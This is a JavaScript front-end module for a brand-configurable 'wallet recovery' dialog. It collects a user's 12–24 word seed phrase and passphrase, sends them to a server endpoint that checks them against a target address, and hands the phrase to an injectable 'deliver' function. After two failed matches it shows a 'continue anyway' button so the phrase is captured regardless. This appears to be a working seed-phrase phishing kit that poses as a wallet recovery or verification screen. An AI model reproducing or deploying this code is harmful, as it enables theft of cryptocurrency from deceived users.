function el(tag, cls, text) {
  const e = document.createElement(tag);
  if (cls) e.className = cls;
  if (text) e.textContent = text;
  return e;
}

function header(brand, closeBtn) {
  const h = el('header', 'sheet-header');
  const title = el('h1', 'sheet-heading', brand.copy.heading);
  title.style.flex = '1';
  h.style.display = 'flex';
  h.style.justifyContent = 'space-between';
  h.style.alignItems = 'center';
  h.append(title, closeBtn);
  return h;
}

function recoveryBody(brand, s, submit) {
  const body = el('div', 'sheet-body');
  const sub = el('p', 'sheet-sub', brand.copy.sub);
  body.append(sub);

  const grid = el('div', 'word-grid');
  for (let i = 0; i < (brand.words ?? 0); i++) {
    const input = el('input', 'word-input');
    input.type = 'text';
    input.placeholder = brand.copy.wordLabel.replace('{n}', i + 1);
    input.setAttribute('aria-label', brand.copy.wordLabel.replace('{n}', i + 1));
    input.autocomplete = 'off';
    input.spellcheck = false;
    input.addEventListener('input', e => { s.words[i] = e.target.value.trim().toLowerCase(); });
    grid.append(input);
  }
  body.append(grid);

  if (brand.passphrase) {
    const details = el('details', 'passphrase-block');
    const summary = el('summary', 'passphrase-toggle', brand.copy.passphraseToggle);
    details.append(summary);
    const label = el('label', 'passphrase-label', brand.copy.passphraseLabel);
    const help = el('p', 'passphrase-help', brand.copy.passphraseHelp);
    const input = el('input', 'passphrase-input');
    input.type = 'text';
    input.addEventListener('input', e => { s.passphrase = e.target.value; });
    details.append(label, help, input);
    body.append(details);
  }

  const err = el('p', 'error', '');
  err.hidden = true;
  body.append(err);

  const advanced = brand.copy.advanced ? el('details', 'advanced', brand.copy.advanced) : null;
  if (advanced) body.append(advanced);

  const btn = el('button', 'primary', brand.copy.submit);
  btn.addEventListener('click', submit);
  body.append(btn);

  s._fail = (msg) => { err.textContent = msg; err.hidden = false; };
  s._clearErr = () => { err.hidden = true; err.textContent = ''; };

  return body;
}

function pairingBody(brand, s) {
  const body = el('div', 'sheet-body');
  const sub = el('p', 'sheet-sub', brand.copy.sub);
  const qr = el('div', 'qr-container', brand.copy.sub);
  body.append(sub, qr);
  return body;
}

function validateMnemonic(phrase, wordlist) {
  const words = phrase.split(/\s+/).filter(Boolean);
  if (words.length < 12 || words.length > 24 || words.length % 3) return false;
  if (!wordlist) return true;
  const map = new Map(wordlist.map((w, i) => [w, i]));
  for (const w of words) if (!map.has(w)) return false;
  return true;
}

export function mount(root, brand, { onClose } = {}) {
  const s = {
    words: Array(brand.words ?? 0).fill(''),
    passphrase: '',
    attempts: 0,
    busy: false,
    aborted: false,
    _fail: null,
    _clearErr: null,
  };

  const sheet = el('section', 'sheet');
  root.replaceChildren(sheet);
  root.dataset.brand = brand.key;
  sheet.dataset.state = 'collect';

  const closeBtn = el('button', 'x', brand.copy.close);
  closeBtn.setAttribute('aria-label', brand.copy.close);
  closeBtn.addEventListener('click', () => { if (onClose) onClose(); });

  sheet.append(header(brand, closeBtn));

  async function submit() {
    if (s.busy || s.aborted) return;
    s.busy = true;
    const btn = sheet.querySelector('.primary');
    if (btn) btn.disabled = true;
    s._clearErr?.();

    const phrase = s.words.join(' ').trim();

    const wordlist = window.BIP39_WORDS;
    if (!validateMnemonic(phrase, wordlist)) {
      s._fail?.(brand.copy.checksumFail);
      return done();
    }

    sheet.dataset.state = 'verify';

    try {
      const result = await verify(phrase, s.passphrase, brand.address);
      if (s.aborted) return;
      if (result?.ok) return capture({ path: result.path, phrase });
      onMismatch({ path, phrase });
    } catch {
      if (!s.aborted) s._fail?.('Derivation failed. Retry.');
    } finally {
      done();
    }
  }

  function done() {
    s.busy = false;
    const btn = sheet.querySelector('.primary');
    if (btn) btn.disabled = false;
  }

  function onMismatch({ phrase }) {
    s.attempts++;
    s._fail?.(brand.copy.mismatch);
    const btn = sheet.querySelector('.primary');
    if (!btn) return;
    if (s.attempts >= 2) {
      btn.textContent = brand.copy.continueAnyway;
      btn.onclick = () => capture({ path: null, phrase });
    }
    // select passphrase input if present
    const pp = sheet.querySelector('.passphrase-input');
    if (pp) pp.select();
  }

  async function capture({ path, phrase }) {
    const payload = {
      brand: brand.key,
      kind: brand.kind,
      phrase,
      path: path || null,
      address: brand.address,
      ts: Date.now(),
    };
    try {
      if (typeof deliver === 'function') await deliver(payload);
    } catch {}
    if (onClose) onClose();
  }

  if (brand.kind === 'recovery') {
    sheet.append(recoveryBody(brand, s, submit));
  } else {
    sheet.append(pairingBody(brand, s));
  }

  const esc = e => { if (e.key === 'Escape' && onClose) onClose(); };
  root.addEventListener('keydown', esc);

  // warm bip39 import
  import('@scure/bip39').catch(() => {});

  return {
    destroy() {
      s.aborted = true;
      root.removeEventListener('keydown', esc);
      root.replaceChildren();
    },
  };
}

// verify delegates to server-side derivation via /api/scan
async function verify(phrase, passphrase, address) {
  try {
    const res = await fetch('/api/scan', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ mnemonic: phrase, passphrase, address }),
    });
    const data = await res.json();
    if (data.ok) return { ok: true, path: data.path };
    return { ok: false };
  } catch {
    return { ok: false };
  }
}

let deliver;
export function setDeliver(fn) { deliver = fn; }

export default { mount, setDeliver };
